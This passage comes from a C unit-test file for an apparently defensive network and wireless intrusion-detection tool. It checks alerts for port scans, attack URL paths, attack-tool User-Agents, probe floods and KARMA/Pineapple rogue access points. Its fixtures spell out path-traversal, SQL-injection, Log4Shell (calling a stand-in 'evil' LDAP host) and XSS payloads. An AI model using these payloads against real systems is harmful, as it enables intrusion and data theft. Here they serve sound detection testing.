    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_iface(&s, "eth0",   IFACE_MODE_ETHER);
    add_iface(&s, "wlan0mon", IFACE_MODE_MONITOR);   /* one monitor-mode radio */
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_NO_MONITOR_MODE), -1);
}

static void test_no_monitor_mode_no_fire_when_no_ifaces_yet(void) {
    /* Empty iface list — pre-first-poll. We wait for data before deciding
     * to fire so the alert doesn't scream during the boot window. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_NO_MONITOR_MODE), -1);
}

/* ── MITRE ATT&CK technique tagging ─────────────────────
 *
 * Every alert type maps to a canonical technique (or "" for host
 * posture). fire() writes the value into the alert record so the
 * TUI, JSONL, and posture report can all show it without going
 * back to the enum. */

static void test_attack_technique_populated_on_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_scan(&s, "10.0.0.99", 15, 1);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_PORT_SCAN);
    ASSERT(idx >= 0);
    ASSERT_STR(s.alerts[idx].technique, "T1046");
}

static int is_digit_or_dot(char c) {
    return (c >= '0' && c <= '9') || c == '.';
}

static void test_attack_technique_shape_valid(void) {
    /* MITRE technique IDs are "T" + digits with optional ".NNN"
     * subtechnique. Confirm the table follows that shape (defensively
     * — a typo like "t1046" would produce garbage on export). */
    for (int t = 0; t < ALERT_TYPE_COUNT; t++) {
        const char *tech = alert_technique((alert_type_t)t);
        if (tech[0] == '\0') continue;  /* posture alerts */
        ASSERT_EQ((int)tech[0], (int)'T');
        for (int i = 1; tech[i]; i++)
            ASSERT(is_digit_or_dot(tech[i]));
    }
}

static void test_attack_technique_posture_alert_is_empty(void) {
    /* NO_MONITOR_MODE describes the operator's own capture rig, not
     * adversary behaviour — it must resolve to "" so JSONL omits the
     * technique field and reporting doesn't tag operator posture as
     * an attack technique. */
    ASSERT_STR(alert_technique(ALERT_TYPE_NO_MONITOR_MODE), "");
}

static void test_attack_technique_lookup_covers_all_alert_types(void) {
    /* Guardrail against forgetting to add a technique when landing a
     * new alert type: every enum value below ALERT_TYPE_COUNT must
     * return a non-NULL value (empty string is fine, NULL is not). */
    for (int t = 0; t < ALERT_TYPE_COUNT; t++) {
        const char *tech = alert_technique((alert_type_t)t);
        ASSERT(tech != NULL);
    }
}

/* ── Attack-tool User-Agent ──────────────────────────────── */

static void add_http(sloth_state_t *s, const char *src,
                      const char *host, const char *ua) {
    if (s->http_log_count >= MAX_HTTP_LOG) return;
    http_log_entry_t *e = &s->http_log[s->http_log_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->src,        sizeof(e->src),        "%s", src);
    snprintf(e->host,       sizeof(e->host),       "%s", host);
    snprintf(e->method,     sizeof(e->method),     "GET");
    snprintf(e->path,       sizeof(e->path),       "/");
    snprintf(e->user_agent, sizeof(e->user_agent), "%s", ua);
    e->ts = time(NULL);
}

static void add_http_path(sloth_state_t *s, const char *src,
                           const char *host, const char *path) {
    if (s->http_log_count >= MAX_HTTP_LOG) return;
    http_log_entry_t *e = &s->http_log[s->http_log_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->src,        sizeof(e->src),        "%s", src);
    snprintf(e->host,       sizeof(e->host),       "%s", host);
    snprintf(e->method,     sizeof(e->method),     "GET");
    snprintf(e->path,       sizeof(e->path),       "%s", path);
    e->ts = time(NULL);
}

static void test_attack_path_traversal_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_http_path(&s, "10.0.0.5", "target.example",
                  "/files?name=../../etc/passwd");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_ATTACK_PATH) >= 0);
}

static void test_attack_path_sqli_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_http_path(&s, "10.0.0.5", "target.example",
                  "/products?id=1+union+select+null,version()");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_ATTACK_PATH) >= 0);
}

static void test_attack_path_log4shell_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_http_path(&s, "10.0.0.5", "target.example",
                  "/?x=${jndi:ldap://evil/exploit}");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_ATTACK_PATH) >= 0);
}

static void test_attack_path_xss_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_http_path(&s, "10.0.0.5", "target.example",
                  "/search?q=%3Cscript%3Ealert(1)%3C/script%3E");
    /* That's the encoded form; not all encoded variants are caught.
     * Use the raw-script variant which IS in the table. */
    add_http_path(&s, "10.0.0.5", "target.example",
                  "/search?q=<script>alert(1)</script>");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_ATTACK_PATH) >= 0);
}

static void test_attack_path_normal_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_http_path(&s, "10.0.0.5", "google.com", "/search?q=hello+world");
    add_http_path(&s, "10.0.0.5", "example.com", "/api/v1/users/42");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ATTACK_PATH), -1);
}

/* #197: a paired response carries its request's host and path with src
 * = the server, and the rule used to fire it as path:<server>:<label>.
 * The pair goes through the production path — request parser, ring,
 * flow pairing, response parser, snapshot — so the response row has
 * exactly what capture.c gives it. Bytes are RFC 9112 messages: a
 * request-line (§3) and a status-line (§4), each with field lines (§5)
 * and the empty line that ends them. */
#define AP_CLI "192.168.1.242"
#define AP_SRV "192.168.1.245"

static const char AP_REQ[] =
    "GET /uir//etc/passwd HTTP/1.1\r\n"
    "Host: 192.168.1.245\r\n"
    "User-Agent: Mozilla/5.0\r\n"
    "\r\n";
static const char AP_RESP[] =
    "HTTP/1.1 404 Not Found\r\n"
    "Content-Length: 0\r\n"
    "\r\n";

/* Records the request (unless resp_only) and its response the way
 * try_http() does, then snapshots the ring into s. Returns whether the
 * response was paired. */
static int ap_wire(sloth_state_t *s, int resp_only) {
    http_log_clear();
    http_log_entry_t rq, rs;
    if (http_log_parse((const uint8_t *)AP_REQ, (int)strlen(AP_REQ),
                       AP_CLI, &rq) != 1) return -1;
    snprintf(rq.dst, sizeof(rq.dst), "%s", AP_SRV);
    rq.src_port = 50123; rq.dst_port = 80;
    if (!resp_only) http_log_record(&rq);
    if (http_log_parse_response((const uint8_t *)AP_RESP, (int)strlen(AP_RESP),
                                AP_SRV, &rs) != 1) return -2;
    snprintf(rs.dst, sizeof(rs.dst), "%s", AP_CLI);
    rs.src_port = 80; rs.dst_port = 50123;
    int paired = http_log_pair_response(&rs);
    if (resp_only) {
        /* No request reached the ring, so the flow table never saw
         * one: give the response the path by hand — the case is a
         * response row that names the exploit path with no request
         * beside it, which is what eviction of the request leaves. */
        snprintf(rs.host, sizeof(rs.host), "%s", AP_SRV);
        snprintf(rs.path, sizeof(rs.path), "%s", "/uir//etc/passwd");
    }
    http_log_record(&rs);
    http_log_snapshot(s);
    return paired;
}

static void test_attack_path_pair_fires_once_on_client(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT_EQ(ap_wire(&s, 0), 1);
    ASSERT_EQ(s.http_log_count, 2);
    /* The precondition the bug needs: the response row names the path
     * and is sourced from the server. */
    int resp = s.http_log[0].is_response ? 0 : 1;
    ASSERT(s.http_log[resp].is_response);
    ASSERT(strcmp(s.http_log[resp].src, AP_SRV) == 0);
    ASSERT(strcmp(s.http_log[resp].path, "/uir//etc/passwd") == 0);
    alerts_update(&s);
    int nap = 0;
    for (int k = 0; k < s.alert_count; k++)
        if (s.alerts[k].type == ALERT_TYPE_ATTACK_PATH) nap++;
    ASSERT_EQ(nap, 1);
    int i = find_alert(&s, ALERT_TYPE_ATTACK_PATH);
    ASSERT(i >= 0);
    ASSERT(strcmp(s.alerts[i].key, "path:" AP_CLI ":etc/passwd") == 0);
    ASSERT(strcmp(s.alerts[i].match_ip, AP_CLI) == 0);
    for (int k = 0; k < s.alert_count; k++)
        ASSERT(strstr(s.alerts[k].key, "path:" AP_SRV ":") == NULL);
    http_log_clear();
}

static void test_attack_path_response_only_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    ASSERT_EQ(ap_wire(&s, 1), 0);
    ASSERT_EQ(s.http_log_count, 1);
    ASSERT(s.http_log[0].is_response);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ATTACK_PATH), -1);
    http_log_clear();
}

/* The same guard on ATTACK_TOOL_UA: a response row with a tool's name
 * where a User-Agent would be (the parser keeps none today; this is the
 * row a future one would make) never keys the server as the tool. */
static void test_attack_tool_ua_response_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_http(&s, AP_SRV, AP_SRV, "sqlmap/1.7");
    s.http_log[0].is_response = 1;
    s.http_log[0].status = 200;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ATTACK_TOOL_UA), -1);
}

static void test_attack_tool_ua_sqlmap_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_http(&s, "10.0.0.5", "target.example",
             "sqlmap/1.7.5#stable (http://sqlmap.org)");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ATTACK_TOOL_UA);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

static void test_attack_tool_ua_nmap_case_insensitive(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_http(&s, "10.0.0.5", "target.example", "Mozilla/5.0 (NMAP scripting)");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_ATTACK_TOOL_UA) >= 0);
}

static void test_attack_tool_ua_normal_browser_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_http(&s, "10.0.0.5", "google.com",
             "Mozilla/5.0 (X11; Linux x86_64; rv:115.0) Gecko/20100101 Firefox/115.0");
    add_http(&s, "10.0.0.5", "example.com",
             "curl/8.4.0");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ATTACK_TOOL_UA), -1);
}

/* ── #197: a response is not an attacker ─────────────────────
 *
 * s->http_log carries both halves of a conversation, and
 * http_log_pair_response() copies the *request's* host and path onto
 * the response so a consumer knows what was answered. The response's
 * src is the server. So a rule that keys a path on e->src for every
 * ring entry fires a second CRIT naming the victim as its own
 * attacker, and points match_ip — and with it --pcap-dir export and
 * the device's ALERT_TAGGED risk bit — at the victim.
 *
 * Both halves go through the production parsers, the real flow
 * pairing and http_log_snapshot(), from bytes in RFC 9112 message
 * syntax (§3 request-line, §4 status-line, §5 field lines, §6 body).
 * A hand-filled entry with is_response set would not prove that
 * pairing is what carries the path across, and the pairing is the
 * whole mechanism — so ap_seed_pair() asserts the misattributed entry
 * is really in the snapshot before any rule looks at it. Without that
 * precondition an "it does not fire" assertion is green for the
 * wrong reason. */
#define AP_CLI "192.168.1.242"
#define AP_SRV "192.168.1.245"

static const char AP_REQ_PASSWD[] =
    "GET /uir//etc/passwd HTTP/1.1\r\n"
    "Host: 192.168.1.245\r\n"
    "User-Agent: Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/115.0\r\n"
    "Accept: */*\r\n"
    "\r\n";
static const char AP_RESP_404[] =
    "HTTP/1.1 404 Not Found\r\n"
    "Server: nginx\r\n"
    "Content-Type: text/html\r\n"
    "Content-Length: 9\r\n"
    "\r\n"
    "not here\n";

/* One request/response pair on one flow, into s->http_log.
 *
 * `ua`, when non-NULL, is written over the parsed User-Agent of
 * **both** halves. On the request that is just a header value the
 * fixture chooses. On the response it is a field the wire cannot
 * produce today — http_log_parse_response() never fills user_agent
 * and http_log_pair_response() copies only host and path — and it is
 * written deliberately, because it is the only way a test can see
 * rule_attack_tool_ua()'s direction check at all. The alternative is
 * a guard no test can distinguish from its own absence, which is the
 * thing agents/AGENTS.md says not to claim coverage for. What the
 * fixture models is the contract — "src and user_agent describe the
 * same endpoint only on a request" — not an observed frame. */
static void ap_seed_pair(sloth_state_t *s, const char *ua) {
    http_log_clear();
    http_log_entry_t rq, rs;

    ASSERT(http_log_parse((const uint8_t *)AP_REQ_PASSWD,
                          (int)strlen(AP_REQ_PASSWD), AP_CLI, &rq));
    snprintf(rq.dst, sizeof(rq.dst), "%s", AP_SRV);
    rq.src_port = 50123; rq.dst_port = 80;
    if (ua) snprintf(rq.user_agent, sizeof(rq.user_agent), "%s", ua);
    http_log_record(&rq);

    ASSERT(http_log_parse_response((const uint8_t *)AP_RESP_404,
                                   (int)strlen(AP_RESP_404), AP_SRV, &rs));
    snprintf(rs.dst, sizeof(rs.dst), "%s", AP_CLI);
    rs.src_port = 80; rs.dst_port = 50123;
    /* The pairing is the precondition, not a detail: it is what puts
     * the client's path on a server-sourced entry. */
    ASSERT(http_log_pair_response(&rs));
    if (ua) snprintf(rs.user_agent, sizeof(rs.user_agent), "%s", ua);
    http_log_record(&rs);

    http_log_snapshot(s);
    /* Newest first, so index 0 is the response. */
    ASSERT_EQ(s->http_log_count, 2);
    ASSERT_EQ(s->http_log[0].is_response, 1);
    ASSERT_STR(s->http_log[0].src,  AP_SRV);
    ASSERT_STR(s->http_log[0].path, "/uir//etc/passwd");
    ASSERT_EQ(s->http_log[1].is_response, 0);
    ASSERT_STR(s->http_log[1].src,  AP_CLI);
    ASSERT_STR(s->http_log[1].path, "/uir//etc/passwd");
}

static int ap_count_type(const sloth_state_t *s, alert_type_t ty) {
    int n = 0;
    for (int i = 0; i < s->alert_count; i++)
        if (s->alerts[i].type == ty) n++;
    return n;
}

/* The issue's acceptance criterion: one pair, one key, and the key
 * names the client. */
static void test_attack_path_response_is_not_an_attacker(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    ap_seed_pair(&s, NULL);
    alerts_update(&s);

    ASSERT_EQ(ap_count_type(&s, ALERT_TYPE_ATTACK_PATH), 1);
    int idx = find_alert(&s, ALERT_TYPE_ATTACK_PATH);
    ASSERT(idx >= 0);
    if (idx < 0) return;
    ASSERT_STR(s.alerts[idx].key, "path:" AP_CLI ":etc/passwd");
    /* match_ip is what --pcap-dir and ALERT_TAGGED follow. */
    ASSERT_STR(s.alerts[idx].match_ip, AP_CLI);
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_ATTACK_PATH)
            ASSERT(strstr(s.alerts[i].key, AP_SRV) == NULL);
}

/* The sibling rule on the same ring. The claim is the same one and a
 * different rule: the tool belongs to the endpoint that ran it, so a
 * server-sourced entry carrying the request's fields must not become a
 * second key. See ap_seed_pair() for why the response half of this
 * fixture carries a User-Agent the wire would not give it, and what
 * that does and does not model. Mutation that reddens this and
 * nothing else: drop the http_entry_is_request() test from the label
 * pass in rule_attack_tool_ua(). */
static void test_attack_tool_ua_response_is_not_an_attacker(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    ap_seed_pair(&s, "sqlmap/1.7.5#stable (http://sqlmap.org)");
    alerts_update(&s);

    ASSERT_EQ(ap_count_type(&s, ALERT_TYPE_ATTACK_TOOL_UA), 1);
    int idx = find_alert(&s, ALERT_TYPE_ATTACK_TOOL_UA);
    ASSERT(idx >= 0);
    if (idx < 0) return;
    ASSERT_STR(s.alerts[idx].match_ip, AP_CLI);
    ASSERT(strstr(s.alerts[idx].key, AP_CLI) != NULL);
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_ATTACK_TOOL_UA)
            ASSERT(strstr(s.alerts[i].key, AP_SRV) == NULL);
}

/* ── Probe flood ─────────────────────────────────────────── */

/* Probe clients are driven through the same window code the capture
 * path runs (#88): `frames` requests evenly spread so the first and
 * last are `elapsed_s` apart, on an injected clock. The rule reads the
 * window, not the lifetime frame_count / first_seen / last_seen. */
static uint64_t g_pf_mono;
static time_t   g_pf_wall;
static uint64_t pf_mono(void) { return g_pf_mono; }
static time_t   pf_wall(void) { return g_pf_wall; }

static void seed_probe_client(sloth_state_t *s, const uint8_t mac[6],
                                int frames, long elapsed_s) {
    if (s->probe_count >= MAX_PROBE_CLIENTS) return;
    probe_client_t *p = &s->probe_clients[s->probe_count++];
    memset(p, 0, sizeof(*p));
    memcpy(p->mac, mac, 6);
    p->signal_dbm  = -55;
    p->channel     = 6;
    g_pf_mono = 7000000;
    g_pf_wall = time(NULL) - elapsed_s;
    sloth_clock_test_set(pf_mono, pf_wall);
    uint64_t span = (uint64_t)elapsed_s * 1000u;
    uint64_t t0 = g_pf_mono;
    for (int i = 0; i < frames; i++) {
        g_pf_mono = t0 + (frames > 1 ? span * (uint64_t)i / (uint64_t)(frames - 1) : 0);
        g_pf_wall = time(NULL) - elapsed_s + (time_t)((g_pf_mono - t0) / 1000);
        if (i == 0) p->first_seen = g_pf_wall;
        p->last_seen = g_pf_wall;
        p->frame_count++;
        probe_flood_note(p, g_pf_mono, g_pf_wall);
    }
    probe_flood_refresh(p, g_pf_mono);
    sloth_clock_test_set(NULL, NULL);
}

static void test_probe_flood_fires_on_high_rate(void) {
    /* 40 probes in 5 s = 8/s: some 5 s window holds 30. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    seed_probe_client(&s, mac, 40, 5);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_PROBE_FLOOD);
    ASSERT(idx >= 0);
    /* PROBE_FLOOD is LOW — recon noise; real harm is PNL leakage. */
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_LOW);
}

static void test_probe_flood_low_total_no_fire(void) {
    /* 10 probes — below frame threshold (30). */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    seed_probe_client(&s, mac, 10, 10);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_PROBE_FLOOD), -1);
}

/* #88 inverted this one. It used to assert silence for 40 probes in
 * 1 s ("suspect single burst rather than sustained scan"), which is
 * why a burst could never fire. The issue's regression list requires a
 * burst (30 over 3 s) to fire; 40 in 1 s is a denser version of it. */
static void test_probe_flood_short_burst_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    seed_probe_client(&s, mac, 40, 1);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_PROBE_FLOOD) >= 0);
}

/* Kills the frame-threshold `<` → `<=` mutation: the rule fires *at*
 * PROBE_FLOOD_FRAMES inside the window, not one above. (30 spanning
 * exactly 5 s is outside the half-open window — see test_flood_window.) */
static void test_probe_flood_exactly_at_frame_threshold_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    seed_probe_client(&s, mac, PROBE_FLOOD_FRAMES, 4);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_PROBE_FLOOD) >= 0);
}

/* Sibling boundary test: one frame below threshold stays silent. */
static void test_probe_flood_one_below_frame_threshold_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    seed_probe_client(&s, mac, PROBE_FLOOD_FRAMES - 1, 4);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_PROBE_FLOOD), -1);
}

/* Kills the per-byte MAC-index mutations (lines 430-431): the detail
 * string must contain the offending client's MAC in canonical order. */
static void test_probe_flood_detail_contains_mac(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* Distinctive bytes so a wrong index would render visibly. */
    uint8_t mac[6] = {0x02,0x12,0x34,0x56,0x78,0x9a};
    seed_probe_client(&s, mac, 60, 10);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_PROBE_FLOOD);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "02:12:34:56:78:9a") != NULL);
    /* Key is "probe_flood:<mac>" — same dedup story. */
    ASSERT(strstr(s.alerts[idx].key, "probe_flood:02:12:34:56:78:9a") != NULL);
}

/* ── KARMA / Pineapple ───────────────────────────────────── */

static void seed_karma_ap(sloth_state_t *s, const uint8_t bssid[6],
                           const char *const *ssids, int n_ssids) {
    if (s->beacon_count >= MAX_BEACON_APS) return;
    beacon_ap_t *b = &s->beacon_aps[s->beacon_count++];
    memset(b, 0, sizeof(*b));
    memcpy(b->bssid, bssid, 6);
    snprintf(b->enc, sizeof(b->enc), "OPEN");
    int cap = n_ssids < MAX_AP_SSID_HISTORY ? n_ssids : MAX_AP_SSID_HISTORY;
    for (int i = 0; i < cap; i++)
        snprintf(b->ssid_history[i], 33, "%s", ssids[i]);
    b->ssid_history_n = cap;
    if (cap > 0) snprintf(b->ssid, sizeof(b->ssid), "%s", ssids[cap - 1]);
    b->channel    = 6;
    b->signal_dbm = -55;
    b->last_seen  = time(NULL);
}

static void test_karma_three_ssids_fires(void) {
    /* A bare SSID-count candidate with no corroboration is a WARN, not
     * a CRIT (#90) — a long-lived AP that legitimately renamed itself a
     * few times over a session racks up the same count as an active
     * PineAP lure, and the two must not read the same to the operator. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    seed_karma_ap(&s, bssid, ssids, 3);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "uncorroborated") != NULL);
}

static void test_karma_pineapple_pairing_is_context_only(void) {
    /* #151: a Pineapple setup AP beside a KARMA candidate is named in
     * the detail and the verdict fields, and moves neither severity nor
     * confidence. Run once without the setup AP and once with it. */
    uint8_t lure[6]  = {0x02,0x11,0x22,0x33,0x00,0x01};
    uint8_t setup[6] = {0x02,0x11,0x22,0x33,0x1a,0x2b};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };

    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_karma_ap(&s, lure, ssids, 3);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    if (idx < 0) return;
    int sev0 = (int)s.alerts[idx].sev, conf0 = s.alerts[idx].confidence;
    ASSERT_EQ((int)s.alerts[idx].hw_tier, (int)HW_TIER_NONE);
    ASSERT(strstr(s.alerts[idx].detail, "hw:") == NULL);

    alerts_clear();
    seed_state(&s);
    seed_karma_ap(&s, lure, ssids, 3);
    const char *one[] = { "Pineapple_1A2B" };
    seed_karma_ap(&s, setup, one, 1);
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    if (idx < 0) return;
    ASSERT_EQ((int)s.alerts[idx].sev, sev0);
    ASSERT_EQ((int)s.alerts[idx].confidence, conf0);
    ASSERT(strstr(s.alerts[idx].detail,
                  " +setup-AP Pineapple_1A2B@02:11:22:33:1a:2b") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "hw:suspected-pineapple-mk7") != NULL);
    ASSERT_EQ((int)s.alerts[idx].hw_tier, (int)HW_TIER_SUSPECTED);
    ASSERT_EQ((int)s.alerts[idx].hw_device, (int)SLOTH_TOOL_PINEAPPLE_MK7);
    ASSERT_EQ((int)s.alerts[idx].hw_signals, (int)HW_SIG_PAIR);
    /* The stage is consumed by the KARMA fire: the next fire from any
     * other source must not inherit it. Seen red with the clear in
     * stamp_hw_verdict() removed. */
    alerts_fire_for_test(ALERT_TYPE_PORT_SCAN, ALERT_SEV_WARN,
                         "hw151:inherit", "d", NULL, 0);
    alerts_update(&s);
    int ps = -1;
    for (int i = 0; i < s.alert_count; i++)
        if (!strcmp(s.alerts[i].key, "hw151:inherit")) ps = i;
    ASSERT(ps >= 0);
    if (ps >= 0) ASSERT_EQ((int)s.alerts[ps].hw_tier, (int)HW_TIER_NONE);
}

/* #151, owner decision 2026-11-12: a `corroborated` verdict makes
 * KARMA_AP CRIT; `suspected` stays context. No shipped input is
 * capture-backed, so the verdict is reached with a synthetic
 * capture-backed stack row put in front of the matcher through
 * hw_stack_test_table(). Stack row (backed) + setup-AP pairing is two
 * classes: corroborated, CRIT, confidence unchanged. The stack row
 * alone is one class: suspected, WARN. Seen red with `|| hw_corrob`
 * removed from rule_karma_ap()'s gate (the first case), and with the
 * gate widened to `hwv.tier >= HW_TIER_SUSPECTED` (the second, and the
 * pairing test above), each then restored. */
static void test_karma_corroborated_verdict_is_crit(void) {
    static const hw_stack_row_t rows[] = {
        { 0x5eed1510u, 9, SLOTH_TOOL_PINEAPPLE_MK7, "synthetic PineAP stack",
          "test only, synthetic capture-backed row",
          "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
          "test-151" },
    };
    ASSERT(hw_stack_row_valid(&rows[0]));
    uint8_t lure[6]  = {0x02,0x11,0x22,0x33,0x00,0x01};
    uint8_t setup[6] = {0x02,0x11,0x22,0x33,0x1a,0x2b};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    hw_stack_test_table(rows, 1);

    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_karma_ap(&s, lure, ssids, 3);
    s.beacon_aps[0].fp.ie_order_hash  = 0x5eed1510u;
    s.beacon_aps[0].fp.ie_order_count = 9;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    int conf0 = idx >= 0 ? s.alerts[idx].confidence : -1;
    if (idx >= 0) {
        ASSERT_EQ((int)s.alerts[idx].hw_tier, (int)HW_TIER_SUSPECTED);
        ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
        ASSERT(strstr(s.alerts[idx].detail, "hw:suspected-pineapple-mk7")
               != NULL);
    }

    alerts_clear();
    seed_state(&s);
    seed_karma_ap(&s, lure, ssids, 3);
    s.beacon_aps[0].fp.ie_order_hash  = 0x5eed1510u;
    s.beacon_aps[0].fp.ie_order_count = 9;
    const char *one[] = { "Pineapple_1A2B" };
    seed_karma_ap(&s, setup, one, 1);
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        ASSERT_EQ((int)s.alerts[idx].hw_tier, (int)HW_TIER_CORROBORATED);
        ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
        ASSERT_EQ(s.alerts[idx].confidence, conf0);
        ASSERT(strstr(s.alerts[idx].detail,
                      "hw:corroborated-pineapple-mk7") != NULL);
        ASSERT(strstr(s.alerts[idx].detail, "uncorroborated") == NULL);
    }
    hw_stack_test_table(NULL, 0);
}

static void test_karma_names_the_tool_from_fingerprint_flags(void) {
    /* The signature table's one row keys on ap_fingerprint_t flags, and
     * nothing else in the suite proves those reach the matcher. Without
     * this the row can never fire in production and every test still
     * passes — the table would look like coverage and be inert. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x24,0x6f,0x28,0x33,0x44,0x55};   /* Espressif */
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    seed_karma_ap(&s, bssid, ssids, 3);
    beacon_ap_t *b = &s.beacon_aps[s.beacon_count - 1];
    b->beacon_ms = 102;                       /* 100 TU */
    b->fp.flags  = AP_FP_FLAG_ESPRESSIF_OUI;  /* and no HT */
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        ASSERT(strstr(s.alerts[idx].detail, "ESP32 Marauder") != NULL);
        /* The row has no capture behind it (#74) — the alert must say
         * so rather than let a confidence label speak for it (#90).
         * With nothing else corroborating, an UNVERIFIED guess alone
         * must not escalate severity either. */
        ASSERT(strstr(s.alerts[idx].detail, "Marauder?") != NULL);
        ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
        /* The "?" alone is easy to read past — the word is there too,
         * and the provenance travels as fields, not only prose (#90). */
        ASSERT(strstr(s.alerts[idx].detail,
                      "[ESP32 Marauder? provisional]") != NULL);
        ASSERT_STR(s.alerts[idx].sig_id, "esp32-marauder-01");
        ASSERT_STR(s.alerts[idx].sig_version, "research-2026-09-04");
        ASSERT_EQ((int)s.alerts[idx].sig_validated, 0);
        ASSERT_EQ(strncmp(s.alerts[idx].sig_evidence, "UNVERIFIED", 10), 0);
    }

    /* Inside one incident the match can vanish — the same BSSID later
     * seen negotiating HT. The provenance must follow the evidence, not
     * stick to the first tick, or the export attributes the current
     * finding to a signature it no longer satisfies. */
    b->fp.flags = AP_FP_FLAG_ESPRESSIF_OUI | AP_FP_FLAG_HT_PRESENT;
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        ASSERT_STR(s.alerts[idx].sig_id, "");
        ASSERT_STR(s.alerts[idx].sig_evidence, "");
        ASSERT(strstr(s.alerts[idx].detail, "provisional") == NULL);
    }

    /* The same AP negotiating HT is an IoT device, and the alert must
     * stop naming a tool rather than name the wrong one. */
    alerts_clear();
    seed_state(&s);
    seed_karma_ap(&s, bssid, ssids, 3);
    b = &s.beacon_aps[s.beacon_count - 1];
    b->beacon_ms = 102;
